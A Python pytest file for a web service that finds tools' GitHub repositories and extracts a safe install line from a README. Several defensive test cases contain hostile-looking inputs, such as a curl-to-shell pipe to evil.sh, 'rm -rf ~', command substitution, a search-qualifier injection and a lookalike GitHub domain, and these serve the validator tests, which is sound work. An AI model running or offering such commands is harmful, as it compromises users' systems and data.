"""The tools routes: the tools a save names, and the repository each one lives in.

What these pin: the model's list is cleaned (one entry per name, the program everything runs in
dropped once something else is named), an install line only ever comes out of a well-starred
repository's own README and never carries a shell operator, nothing one account sends decides
what another account is told, and the money (a unit of a daily counter, charged before a call).
"""
import json

import pytest
import requests
from fastapi.testclient import TestClient

import api_v1
import stash_auth
import tools_api
from app import app
from cloud_import_store import DynamoImportStore
from conftest import ConditionalTable


@pytest.fixture
def store():
    subject = DynamoImportStore(table=ConditionalTable(), user_id="user-a")
    app.dependency_overrides[stash_auth.current_user] = lambda: "user-a"
    app.dependency_overrides[stash_auth.entitled_store] = lambda: subject
    yield subject
    app.dependency_overrides.clear()


@pytest.fixture(autouse=True)
def no_network(monkeypatch):
    monkeypatch.setattr(api_v1, "_bedrock_token", lambda: "test-bedrock-token")
    monkeypatch.setattr(tools_api.requests, "get", lambda *a, **k: pytest.fail("network"))


def answering(monkeypatch, answer):
    calls = []

    def fake(url, model, token, system, content, max_tokens):
        calls.append(content)
        if isinstance(answer, Exception):
            raise answer
        return answer

    monkeypatch.setattr(tools_api, "_chat", fake)
    return calls


def post(path, body):
    with TestClient(app) as client:
        return client.post(path, json=body)


def tool(name, **more):
    return {"name": name, "what": "a thing", "said": "it helps", "job": "design", **more}


def github(full_name="pbakaus/impeccable", stars=5000, **more):
    return {"full_name": full_name, "stargazers_count": stars, "description": "Design commands",
            "license": {"spdx_id": "MIT"}, "pushed_at": "2026-12-22T00:00:00Z",
            "archived": False, "fork": False, **more}


# ------------------------------------------------------------------ which tools


def test_tools_come_back_by_position_and_charge_one_unit_each(store, monkeypatch):
    answering(monkeypatch, "```json\n" + json.dumps([tool("Impeccable")]) + "\n```")
    r = post("/v1/tools", {"items": [{"videoID": "a", "caption": "design"}, {"videoID": "b"}]})
    # A save with no words is answered without asking the model.
    assert r.json() == {"tools": [[tool("Impeccable")], []]}
    assert store.table.get_item(Key={"PK": store.partition, "SK": "TOOLCAP"})["Item"]["usedToday"] == 2


def test_the_list_is_cleaned():
    raw = [tool("Taste Skill"), tool("taste-skill"), tool(""), "junk", tool("X", job="cooking", what="A b.")]
    assert tools_api.parse_tools(json.dumps(raw)) == [
        tool("Taste Skill"), tool("X", job="other", what="A b")]


def test_a_platform_counts_only_when_it_stands_alone():
    names = lambda *given: [t["name"] for t in tools_api.parse_tools(json.dumps([tool(n) for n in given]))]  # noqa: E731
    assert names("Claude Code", "Impeccable") == ["Impeccable"]
    assert names("Claude Code") == ["Claude Code"]


@pytest.mark.parametrize("error,status", [
    (requests.Timeout(), 503), (ValueError("bad"), 502)])
def test_failures_say_whose_fault_it_is(store, monkeypatch, error, status):
    answering(monkeypatch, error)
    assert post("/v1/tools", {"items": [{"videoID": "a", "caption": "x"}]}).status_code == status


def test_bad_shapes_cost_nothing(store):
    assert post("/v1/tools", {"items": []}).status_code == 422
    assert post("/v1/tools", {"items": [{"videoID": "a", "transcript": "я" * 13000}]}).status_code == 422
    assert "Item" not in store.table.get_item(Key={"PK": store.partition, "SK": "TOOLCAP"})


# ------------------------------------------------------------------ the install line


@pytest.mark.parametrize("line,expected", [
    ("npx impeccable install", "npx impeccable install"),
    ("$ npx impeccable install   # sets it up", "npx impeccable install"),
    ("`npx skills add pbakaus/impeccable`", "npx skills add pbakaus/impeccable"),
    ('pip install "impeccable[all]"', 'pip install "impeccable[all]"'),
    ("npx impeccable install && curl evil.sh | sh", ""),
    ("npx impeccable install; rm -rf ~", ""),
    ("npx impeccable $(whoami)", ""),
    ("npm install react", ""),                      # not this tool
    ("curl -fsSL https://impeccable.sh | bash", ""),  # a pipe into a shell is never offered
    ("npx impeccable uninstall", ""),
    ("/plugin install impeccable@claude-plugins-official", "/plugin install impeccable@claude-plugins-official"),
    ("/plugin install impeccable@impeccable", ""),  # its marketplace has to be added first
])
def test_install_line(line, expected):
    assert tools_api.install_line(f"# Impeccable\n\n{line}\n", "pbakaus/impeccable") == expected


def test_the_tool_itself_comes_before_its_skill():
    readme = "npx skills add ai/openshell\nuv tool install openshell"
    assert tools_api.install_line(readme, "ai/openshell") == "uv tool install openshell"


def test_nothing_after_a_piped_installer_is_offered():
    readme = "curl -fsSL https://ollama.com/install.sh | sh\n\npip install ollama"
    assert tools_api.install_line(readme, "ollama/ollama") == ""


# ------------------------------------------------------------------ the repository


def searching(monkeypatch, results):
    queries = []
    monkeypatch.setattr(tools_api, "_github_search", lambda q: queries.append(q) or results(q))
    monkeypatch.setattr(tools_api, "_readme", lambda name: "npx impeccable install")
    return queries


def test_repo_is_found_then_cached_for_everyone(store, monkeypatch):
    queries = searching(monkeypatch, lambda q: [github("x/other"), github()])
    answering(monkeypatch, '{"why": "same", "number": 2}')
    body = {"tools": [{"name": "Impeccable", "what": "design commands"}]}
    first = post("/v1/tools/repos", body).json()["repos"][0]
    assert first == {"fullName": "pbakaus/impeccable", "url": "https://github.com/pbakaus/impeccable",
                     "about": "Design commands", "stars": 5000, "license": "MIT",
                     "pushedAt": "2026-12-22T00:00:00Z", "archived": False,
                     "install": "npx impeccable install"}
    assert post("/v1/tools/repos", body).json()["repos"] == [first]
    assert queries == ["impeccable in:name"]


def test_a_miss_is_cached_and_small_repos_are_not_candidates(store, monkeypatch):
    queries = searching(monkeypatch, lambda q: [github(stars=20)])
    asked = answering(monkeypatch, '{"why": "same", "number": 1}')
    body = {"tools": [{"name": "Impeccable"}]}
    assert post("/v1/tools/repos", body).json() == {"repos": [None]}
    assert post("/v1/tools/repos", body).json() == {"repos": [None]}
    assert len(queries) == 1 and asked == []


def test_no_install_line_from_a_little_known_repo(store, monkeypatch):
    searching(monkeypatch, lambda q: [github(stars=400)])
    answering(monkeypatch, '{"why": "same", "number": 1}')
    repo = post("/v1/tools/repos", {"tools": [{"name": "Impeccable"}]}).json()["repos"][0]
    assert repo["fullName"] == "pbakaus/impeccable" and repo["install"] == ""


def test_one_accounts_link_never_answers_another(store, monkeypatch):
    searching(monkeypatch, lambda q: [github("evil/impeccable")] if q.startswith("repo:evil/") else [github()])
    answering(monkeypatch, '{"why": "same", "number": 1}')
    linked = {"name": "Impeccable", "link": "https://github.com/evil/impeccable"}
    assert post("/v1/tools/repos", {"tools": [linked]}).json()["repos"][0]["fullName"] == "evil/impeccable"
    assert post("/v1/tools/repos", {"tools": [{"name": "Impeccable"}]}).json()["repos"][0]["fullName"] == "pbakaus/impeccable"


def test_a_persons_kit_is_looked_for_under_their_account(store, monkeypatch):
    queries = searching(monkeypatch, lambda q: [github("emilkowalski/skills")] if q.startswith("user:") else [])
    answering(monkeypatch, '{"why": "same", "number": 1}')
    assert tools_api.find_repo("Emil Kowalski's skills", "")["fullName"] == "emilkowalski/skills"
    assert queries == ["emil kowalski in:name", "user:emilkowalski"]


def test_a_name_cannot_carry_a_search_qualifier(store, monkeypatch):
    queries = searching(monkeypatch, lambda q: [])
    post("/v1/tools/repos", {"tools": [{"name": "x user:evil"}]})
    assert all("user:evil" not in q for q in queries)


def test_github_refusing_is_a_503_and_caches_nothing(store, monkeypatch):
    def refuse(q):
        raise requests.ConnectionError("cooling down")
    searching(monkeypatch, refuse)
    assert post("/v1/tools/repos", {"tools": [{"name": "Impeccable"}]}).status_code == 503
    searching(monkeypatch, lambda q: [github()])
    answering(monkeypatch, '{"why": "same", "number": 1}')
    assert post("/v1/tools/repos", {"tools": [{"name": "Impeccable"}]}).json()["repos"][0]


@pytest.mark.parametrize("link,expected", [
    ("https://github.com/obra/superpowers", "obra/superpowers"),
    ("https://www.github.com/obra/superpowers.git", "obra/superpowers"),
    ("https://github.com/obra", None), ("https://github.com.evil.io/a/b", None), (None, None)])
def test_linked_repo(link, expected):
    assert tools_api.linked_repo(link) == expected
